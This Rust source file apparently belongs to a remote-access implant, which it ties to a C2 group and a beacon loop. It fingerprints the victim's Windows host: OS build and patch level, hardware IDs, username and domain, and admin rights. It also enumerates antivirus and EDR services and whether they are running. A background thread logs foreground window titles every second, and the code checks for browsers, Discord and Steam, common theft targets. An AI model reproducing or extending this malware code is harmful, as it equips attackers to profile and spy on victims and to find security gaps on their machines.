use shared::models::client::{ClientInfo, DiskInfo, NetworkInfo};
use std::collections::VecDeque;
use std::sync::{Mutex, OnceLock};
use sysinfo::System;

static OS_VERSION: OnceLock<String> = OnceLock::new();
static HOTFIXES: OnceLock<Vec<String>> = OnceLock::new();
static GPU_NAME: OnceLock<Option<String>> = OnceLock::new();
static ANTIVIRUS: OnceLock<Option<Vec<String>>> = OnceLock::new();
static SYSTEM: OnceLock<Mutex<System>> = OnceLock::new();

fn get_os_version() -> String {
    let mut os_ver = System::long_os_version().unwrap_or_else(|| "Unknown".to_string());
    let hk_local_machine = winreg::RegKey::predef(winreg::enums::HKEY_LOCAL_MACHINE);
    if let Ok(cur_ver) =
        hk_local_machine.open_subkey("SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion")
    {
        let display_version: String = cur_ver.get_value("DisplayVersion").unwrap_or_default();
        let build_num: String = cur_ver.get_value("CurrentBuildNumber").unwrap_or_default();
        if !display_version.is_empty() && !build_num.is_empty() {
            os_ver = format!("{os_ver} {display_version} (Build {build_num})");
        }
    }
    os_ver
}

fn get_hotfixes() -> Vec<String> {
    let mut hotfixes = Vec::new();
    let hk_local_machine = winreg::RegKey::predef(winreg::enums::HKEY_LOCAL_MACHINE);
    
    if let Ok(packages) = hk_local_machine.open_subkey("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Component Based Servicing\\Packages") {
        for name in packages.enum_keys().filter_map(|k| k.ok()) {
            if (name.starts_with("Package_for_KB") || name.starts_with("Package_for_RollupFix"))
                && let Ok(pkg) = packages.open_subkey(&name)
                    && let Ok(state) = pkg.get_value::<u32, _>("CurrentState")
                        && state == 112 { // 112 = Installed
                            if let Some(idx) = name.find("KB") {
                                let rest = &name[idx..];
                                let end = rest.find('~').unwrap_or(rest.len());
                                let kb = rest[..end].to_string();
                                if !hotfixes.contains(&kb) {
                                    hotfixes.push(kb);
                                }
                            }
                        }
        }
    }
    hotfixes
}

fn get_gpu() -> Option<String> {
    unsafe {
        use windows::Win32::Graphics::Dxgi::{CreateDXGIFactory, IDXGIFactory, DXGI_ADAPTER_DESC};
        if let Ok(factory) = CreateDXGIFactory::<IDXGIFactory>()
            && let Ok(adapter) = factory.EnumAdapters(0) {
                let mut desc: DXGI_ADAPTER_DESC = std::mem::zeroed();
                if adapter.GetDesc(&mut desc).is_ok() {
                    let name = String::from_utf16_lossy(&desc.Description);
                    let name = name.trim_matches(char::from(0)).to_string();
                    if !name.is_empty() {
                        return Some(name);
                    }
                }
            }
    }
    None
}

fn get_service_status(svc_name: &str) -> Option<bool> {
    use windows::Win32::System::Services::{
        OpenSCManagerW, OpenServiceW, QueryServiceStatus,
        SC_MANAGER_CONNECT, SERVICE_QUERY_STATUS, SERVICE_STATUS, SERVICE_RUNNING
    };
    use windows::core::HSTRING;

    unsafe {
        let sc_manager = match OpenSCManagerW(None, None, SC_MANAGER_CONNECT) {
            Ok(h) => h,
            Err(_) => return None,
        };

        let svc_name_w = HSTRING::from(svc_name);
        let service = match OpenServiceW(sc_manager, &svc_name_w, SERVICE_QUERY_STATUS) {
            Ok(h) => h,
            Err(_) => {
                let _ = windows::Win32::System::Services::CloseServiceHandle(sc_manager);
                return None;
            }
        };

        let mut status: SERVICE_STATUS = std::mem::zeroed();
        let success = QueryServiceStatus(service, &mut status);

        let _ = windows::Win32::System::Services::CloseServiceHandle(service);
        let _ = windows::Win32::System::Services::CloseServiceHandle(sc_manager);

        if success.is_ok() {
            Some(status.dwCurrentState == SERVICE_RUNNING)
        } else {
            None
        }
    }
}

fn get_antivirus() -> Option<Vec<String>> {
    let mut avs = Vec::new();
    let hk_local_machine = winreg::RegKey::predef(winreg::enums::HKEY_LOCAL_MACHINE);
    
    if let Ok(services) = hk_local_machine.open_subkey("SYSTEM\\CurrentControlSet\\Services") {
        let known_avs = [
            ("WinDefend", "Windows Defender"),
            ("WdNisSvc", "Windows Defender Antivirus Network Inspection Service"),
            ("Sense", "Windows Defender Advanced Threat Protection"),
            ("MBAMService", "Malwarebytes"),
            ("mbamwebprotection", "Malwarebytes Web Protection"),
            ("KAVFS", "Kaspersky"),
            ("klnagent", "Kaspersky Security Center"),
            ("Symantec AntiVirus", "Symantec"),
            ("SepMasterService", "Symantec Endpoint Protection"),
            ("VSServ", "Bitdefender"),
            ("McAfeeFramework", "McAfee"),
            ("McShield", "McAfee Endpoint Security"),
            ("SAVAdminService", "Sophos"),
            ("Sophos AutoUpdate Service", "Sophos"),
            ("PccNTMon", "Trend Micro"),
            ("TMBMServer", "Trend Micro"),
            ("ESET Service", "ESET"),
            ("ekrn", "ESET"),
            ("CrsSvc", "CrowdStrike Falcon"),
            ("csagent", "CrowdStrike Falcon"),
            ("Cybereason", "Cybereason ActiveProbe"),
            ("SentinelAgent", "SentinelOne"),
            ("CarbonBlack", "Carbon Black"),
            ("CylanceSvc", "CylancePROTECT"),
        ];
        
        for &(svc, name) in known_avs.iter() {
            if services.open_subkey(svc).is_ok() {
                let status_suffix = match get_service_status(svc) {
                    Some(true) => " (Active)",
                    Some(false) => " (Inactive)",
                    None => "",
                };
                let full_name = format!("{}{}", name, status_suffix);
                if !avs.contains(&full_name) {
                    avs.push(full_name);
                }
            }
        }
    }
    
    if avs.is_empty() { None } else { Some(avs) }
}

fn get_locale() -> String {
    unsafe {
        let mut buf: [u16; 85] = [0; 85];
        let len = windows::Win32::Globalization::GetUserDefaultLocaleName(&mut buf);
        if len > 0 {
            String::from_utf16_lossy(&buf[..(len as usize - 1)])
        } else {
            "Unknown".to_string()
        }
    }
}

pub fn get_fallback_country() -> String {
    // 1. Try GetUserDefaultGeoName
    unsafe {
        let mut buf = [0u16; 16];
        let len = windows::Win32::Globalization::GetUserDefaultGeoName(&mut buf);
        if len > 0 {
            let name = String::from_utf16_lossy(&buf[..len as usize]);
            let name = name.trim().trim_end_matches(char::from(0)).to_uppercase();
            if name.len() == 2 {
                return name;
            }
        }
    }

    // 2. Try User Default Locale Name (e.g. "en-US", "sv-SE")
    unsafe {
        let mut buf = [0u16; 85];
        let len = windows::Win32::Globalization::GetUserDefaultLocaleName(&mut buf);
        if len > 0 {
            let locale = String::from_utf16_lossy(&buf[..len as usize]);
            let locale = locale.trim_end_matches(char::from(0));
            if let Some(pos) = locale.find('-') {
                let country = &locale[pos + 1..];
                let country = country.trim().to_uppercase();
                if country.len() == 2 {
                    return country;
                }
            }
        }
    }

    // 3. Try Active Keyboard Layout language
    unsafe {
        use windows::Win32::UI::Input::KeyboardAndMouse::GetKeyboardLayout;
        use windows::Win32::Globalization::LCIDToLocaleName;
        
        let layout = GetKeyboardLayout(0);
        let lang_id = (layout.0 as usize) & 0xFFFF;
        if lang_id > 0 {
            let mut buf = [0u16; 85];
            let len = LCIDToLocaleName(
                lang_id as u32,
                Some(&mut buf),
                0,
            );
            if len > 0 {
                let locale = String::from_utf16_lossy(&buf[..len as usize]);
                let locale = locale.trim_end_matches(char::from(0));
                if let Some(pos) = locale.find('-') {
                    let country = &locale[pos + 1..];
                    let country = country.trim().to_uppercase();
                    if country.len() == 2 {
                        return country;
                    }
                }
            }
        }
    }

    "US".to_string()
}


/// Pre-warms the system info static `OnceLock` caches and initial System info
pub fn prewarm_cache() {
    OS_VERSION.get_or_init(get_os_version);
    HOTFIXES.get_or_init(get_hotfixes);
    GPU_NAME.get_or_init(get_gpu);
    ANTIVIRUS.get_or_init(get_antivirus);

    let sys_lock = SYSTEM.get_or_init(|| Mutex::new(System::new()));
    if let Ok(mut sys) = sys_lock.lock() {
        sys.refresh_memory();
        sys.refresh_cpu_usage();
    }
}

/// Gathers the optimal unique system footprint
pub fn gather_info() -> ClientInfo {
    let sys_lock = SYSTEM.get_or_init(|| Mutex::new(System::new()));
    let mut sys = sys_lock.lock().unwrap_or_else(|e| e.into_inner());
    sys.refresh_memory();
    sys.refresh_cpu_usage();

    let hostname = System::host_name().unwrap_or_else(|| "Unknown".to_string());

    let os_version = OS_VERSION.get_or_init(get_os_version).clone();
    let hotfixes = HOTFIXES.get_or_init(get_hotfixes).clone();
    let gpu_name = GPU_NAME.get_or_init(get_gpu).clone();
    let antivirus = ANTIVIRUS.get_or_init(get_antivirus).clone();

    let username = std::env::var("USERNAME")
        .or_else(|_| std::env::var("USER"))
        .unwrap_or_else(|_| "Unknown".to_string());

    let total_memory = sys.total_memory();
    let ram_usage = sys.used_memory();
    let cpu_usage = sys.global_cpu_info().cpu_usage();
    let cpus = sys.cpus();
    let cpu_brand = cpus.first().map_or("UnknownCPU", sysinfo::Cpu::brand);
    let cpu_cores = cpus.len();
    let uptime = sysinfo::System::uptime();
    let last_boot = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_secs())
        .saturating_sub(uptime);

    let is_admin = is_elevated();
    let active_window = get_active_window_title();
    let domain = std::env::var("USERDOMAIN").unwrap_or_else(|_| "Unknown".to_string());
    let arch = std::env::consts::ARCH.to_string();
    let locale = get_locale();

    let disks: Vec<DiskInfo> = sysinfo::Disks::new_with_refreshed_list()
        .iter()
        .map(|d| DiskInfo {
            name: d.name().to_string_lossy().into_owned(),
            file_system: d.file_system().to_string_lossy().into_owned(),
            total_space: d.total_space(),
            available_space: d.available_space(),
            is_removable: d.is_removable(),
        })
        .collect();

    let networks: Vec<NetworkInfo> = sysinfo::Networks::new_with_refreshed_list()
        .iter()
        .map(|(name, data)| NetworkInfo {
            name: name.clone(),
            mac_address: data.mac_address().to_string(),
        })
        .collect();

    // HWID must be derived from stable system identifiers that don't change across
    // OS updates, reboots, or minor hardware changes. Read the unique MachineGuid
    // from the Windows Registry, falling back to CPU/RAM/Hostname if unavailable.
    let mut hwid_raw = String::new();
    let hk_local_machine = winreg::RegKey::predef(winreg::enums::HKEY_LOCAL_MACHINE);
    if let Ok(crypto) = hk_local_machine.open_subkey("SOFTWARE\\Microsoft\\Cryptography") {
        if let Ok(guid) = crypto.get_value::<String, _>("MachineGuid") {
            hwid_raw = guid;
        }
    }

    if hwid_raw.is_empty() {
        hwid_raw = format!(
            "{}-{}-{}-{}",
            hostname,
            cpu_brand,
            cpu_cores,
            total_memory
        );
    }
    
    let hash = blake3::hash(hwid_raw.as_bytes());
    let hwid = hash.to_hex().to_string()[..16].to_uppercase();

    let recent_windows = {
        let mut recent = RECENT_WINDOWS.lock().unwrap_or_else(|e| e.into_inner());
        if recent.is_empty() {
            None
        } else {
            let drained: Vec<String> = recent.drain(..).collect();
            Some(drained)
        }
    };

    ClientInfo {
        hwid,
        hostname,
        domain,
        os_version,
        username,
        cpu_name: cpu_brand.to_string(),
        cpu_cores,
        cpu_usage,
        total_memory,
        ram_usage,
        gpu_name,
        disks,
        networks,
        uptime,
        is_admin,
        active_window,
        ip_address: None,
        geo_location: None,
        isp: None,
        timezone: None,
        arch,
        last_boot,
        hotfixes,
        locale,
        antivirus,
        ping: None,
        version: Some(
            option_env!("PE_FILE_VERSION")
                .unwrap_or(env!("CARGO_PKG_VERSION"))
                .to_string(),
        ),
        group: Some(option_env!("C2_GROUP").unwrap_or("Default").to_string()),
        country_code: Some(get_fallback_country()),
        last_seen: None,
        recent_windows,
        installed_programs: get_installed_programs(),
        default_browser: get_default_browser(),
        sleep_interval: None,
    }
}

pub fn gather_heartbeat(hwid: String) -> shared::models::client::HeartbeatData {
    static SYS: std::sync::OnceLock<std::sync::Mutex<sysinfo::System>> = std::sync::OnceLock::new();
    let mut sys = SYS.get_or_init(|| {
        let mut s = sysinfo::System::new();
        s.refresh_cpu_usage(); // prime the cpu usage
        std::sync::Mutex::new(s)
    }).lock().unwrap_or_else(|e| e.into_inner());

    sys.refresh_memory();
    sys.refresh_cpu_usage();
    
    let cpu_usage = sys.global_cpu_info().cpu_usage();
    let ram_usage = sys.used_memory();
    
    let active_window = get_active_window_title();
    
    let recent_windows = {
        let mut recent = RECENT_WINDOWS.lock().unwrap_or_else(|e| e.into_inner());
        if recent.is_empty() {
            None
        } else {
            let drained: Vec<String> = recent.drain(..).collect();
            Some(drained)
        }
    };

    shared::models::client::HeartbeatData {
        hwid,
        cpu_usage,
        ram_usage,
        active_window,
        recent_windows,
    }
}

static RECENT_WINDOWS: Mutex<VecDeque<String>> = Mutex::new(VecDeque::new());
static LAST_WINDOW_TITLE: Mutex<Option<String>> = Mutex::new(None);

pub static SLEEP_PAUSE: Mutex<()> = Mutex::new(());

/// Starts a background thread that polls the active window title every 1 second
pub fn start_window_watcher() {
    std::thread::spawn(|| {
        loop {
            std::thread::sleep(std::time::Duration::from_secs(1));
            
            // Wrap entire loop body in catch_unwind so a panic here can never
            // kill this thread or poison the SLEEP_PAUSE mutex (which would
            // cascade into crashing the main beacon loop).
            let _ = std::panic::catch_unwind(|| {
                let _guard = SLEEP_PAUSE.lock().unwrap_or_else(|e| e.into_inner());
                
                if let Some(title) = get_active_window_title() {
                    let mut last = LAST_WINDOW_TITLE.lock().unwrap_or_else(|e| e.into_inner());
                    if last.as_ref() != Some(&title) {
                        *last = Some(title.clone());

                        let mut recent = RECENT_WINDOWS.lock().unwrap_or_else(|e| e.into_inner());
                        if !recent.iter().any(|w| w == &title) {
                            recent.push_back(title);
                            if recent.len() > 100 {
                                recent.pop_front(); // O(1) with VecDeque
                            }
                        }
                    }
                }
            });
        }
    });
}

fn get_active_window_title() -> Option<String> {
    unsafe {
        let hwnd = windows::Win32::UI::WindowsAndMessaging::GetForegroundWindow();
        if hwnd.0 == 0 {
            return None;
        }

        let mut title: [u16; 512] = [0; 512];
        let mut result = 0usize;

        let success = windows::Win32::UI::WindowsAndMessaging::SendMessageTimeoutW(
            hwnd,
            windows::Win32::UI::WindowsAndMessaging::WM_GETTEXT,
            windows::Win32::Foundation::WPARAM(title.len()),
            windows::Win32::Foundation::LPARAM(title.as_mut_ptr() as isize),
            windows::Win32::UI::WindowsAndMessaging::SMTO_ABORTIFHUNG,
            50,
            Some(&mut result),
        );

        if success.0 != 0 && result > 0 {
            let len = result.min(title.len() - 1);
            Some(String::from_utf16_lossy(&title[..len]))
        } else {
            None
        }
    }
}

fn is_elevated() -> bool {
    use windows::Win32::Foundation::{CloseHandle, HANDLE};
    use windows::Win32::System::Threading::{GetCurrentProcess, OpenProcessToken};
    use windows::Win32::Security::{GetTokenInformation, TokenElevation, TOKEN_ELEVATION, TOKEN_QUERY};

    unsafe {
        let mut token: HANDLE = HANDLE::default();
        if OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut token).is_ok() {
            let mut elevation = TOKEN_ELEVATION::default();
            let mut size = 0u32;
            let res = GetTokenInformation(
                token,
                TokenElevation,
                Some(&mut elevation as *mut _ as *mut _),
                std::mem::size_of::<TOKEN_ELEVATION>() as u32,
                &mut size,
            );
            let _ = CloseHandle(token);
            if res.is_ok() {
                return elevation.TokenIsElevated != 0;
            }
        }
    }
    false
}

fn check_file_exists(path: &str) -> bool {
    std::path::Path::new(path).exists()
}

fn check_app_path_registry(exe: &str) -> bool {
    let hklm = winreg::RegKey::predef(winreg::enums::HKEY_LOCAL_MACHINE);
    if hklm.open_subkey(format!("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\{}", exe)).is_ok() {
        return true;
    }
    let hkcu = winreg::RegKey::predef(winreg::enums::HKEY_CURRENT_USER);
    if hkcu.open_subkey(format!("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\{}", exe)).is_ok() {
        return true;
    }
    false
}

fn check_chrome() -> bool {
    if check_app_path_registry("chrome.exe") {
        return true;
    }
    if let Ok(pf) = std::env::var("ProgramFiles") {
        if check_file_exists(&format!(r"{}\Google\Chrome\Application\chrome.exe", pf)) {
            return true;
        }
    }
    if let Ok(pf86) = std::env::var("ProgramFiles(x86)") {
        if check_file_exists(&format!(r"{}\Google\Chrome\Application\chrome.exe", pf86)) {
            return true;
        }
    }
    check_file_exists(r"C:\Program Files\Google\Chrome\Application\chrome.exe")
        || check_file_exists(r"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe")
}

fn check_edge() -> bool {
    if check_app_path_registry("msedge.exe") {
        return true;
    }
    if let Ok(pf86) = std::env::var("ProgramFiles(x86)") {
        if check_file_exists(&format!(r"{}\Microsoft\Edge\Application\msedge.exe", pf86)) {
            return true;
        }
    }
    if let Ok(pf) = std::env::var("ProgramFiles") {
        if check_file_exists(&format!(r"{}\Microsoft\Edge\Application\msedge.exe", pf)) {
            return true;
        }
    }
    check_file_exists(r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe")
        || check_file_exists(r"C:\Program Files\Microsoft\Edge\Application\msedge.exe")
}

fn check_brave() -> bool {
    if check_app_path_registry("brave.exe") {
        return true;
    }
    if let Ok(pf) = std::env::var("ProgramFiles") {
        if check_file_exists(&format!(r"{}\BraveSoftware\Brave-Browser\Application\brave.exe", pf)) {
            return true;
        }
    }
    if let Ok(la) = std::env::var("LocalAppData") {
        if check_file_exists(&format!(r"{}\BraveSoftware\Brave-Browser\Application\brave.exe", la)) {
            return true;
        }
    }
    check_file_exists(r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe")
}

fn check_firefox() -> bool {
    if check_app_path_registry("firefox.exe") {
        return true;
    }
    if let Ok(pf) = std::env::var("ProgramFiles") {
        if check_file_exists(&format!(r"{}\Mozilla Firefox\firefox.exe", pf)) {
            return true;
        }
    }
    if let Ok(pf86) = std::env::var("ProgramFiles(x86)") {
        if check_file_exists(&format!(r"{}\Mozilla Firefox\firefox.exe", pf86)) {
            return true;
        }
    }
    check_file_exists(r"C:\Program Files\Mozilla Firefox\firefox.exe")
        || check_file_exists(r"C:\Program Files (x86)\Mozilla Firefox\firefox.exe")
}

fn check_discord() -> bool {
    if let Ok(la) = std::env::var("LocalAppData") {
        if check_file_exists(&format!(r"{}\Discord\Update.exe", la)) {
            return true;
        }
    }
    if let Ok(ap) = std::env::var("APPDATA") {
        if check_file_exists(&format!(r"{}\Discord\Update.exe", ap)) {
            return true;
        }
    }
    if let Ok(userprofile) = std::env::var("USERPROFILE") {
        if check_file_exists(&format!(r"{}\AppData\Local\Discord\Update.exe", userprofile)) {
            return true;
        }
    }
    false
}

fn check_steam() -> bool {
    let hkcu = winreg::RegKey::predef(winreg::enums::HKEY_CURRENT_USER);
    if let Ok(key) = hkcu.open_subkey("Software\\Valve\\Steam") {
        if key.get_value::<String, _>("SteamExe").is_ok() {
            return true;
        }
    }
    if let Ok(pf86) = std::env::var("ProgramFiles(x86)") {
        if check_file_exists(&format!(r"{}\Steam\steam.exe", pf86)) {
            return true;
        }
    }
    if let Ok(pf) = std::env::var("ProgramFiles") {
        if check_file_exists(&format!(r"{}\Steam\steam.exe", pf)) {
            return true;
        }
    }
    check_file_exists(r"C:\Program Files (x86)\Steam\steam.exe")
        || check_file_exists(r"C:\Program Files\Steam\steam.exe")
}

fn get_installed_programs() -> Option<Vec<String>> {
    let mut programs = Vec::new();
    if check_chrome() {
        programs.push("chrome".to_string());
    }
    if check_edge() {
        programs.push("edge".to_string());
    }
    if check_brave() {
        programs.push("brave".to_string());
    }
    if check_firefox() {
        programs.push("firefox".to_string());
    }
    if check_discord() {
        programs.push("discord".to_string());
    }
    if check_steam() {
        programs.push("steam".to_string());
    }
    Some(programs)
}

fn get_default_browser() -> Option<String> {
    let hkcu = winreg::RegKey::predef(winreg::enums::HKEY_CURRENT_USER);
    if let Ok(key) = hkcu.open_subkey("Software\\Microsoft\\Windows\\Shell\\Associations\\UrlAssociations\\http\\UserChoice") {
        if let Ok(prog_id) = key.get_value::<String, _>("ProgId") {
            let prog_id_lower = prog_id.to_lowercase();
            if prog_id_lower.contains("chrome") {
                return Some("chrome".to_string());
            } else if prog_id_lower.contains("edge") {
                return Some("edge".to_string());
            } else if prog_id_lower.contains("brave") {
                return Some("brave".to_string());
            } else if prog_id_lower.contains("firefox") {
                return Some("firefox".to_string());
            } else {
                return Some(prog_id);
            }
        }
    }
    None
}
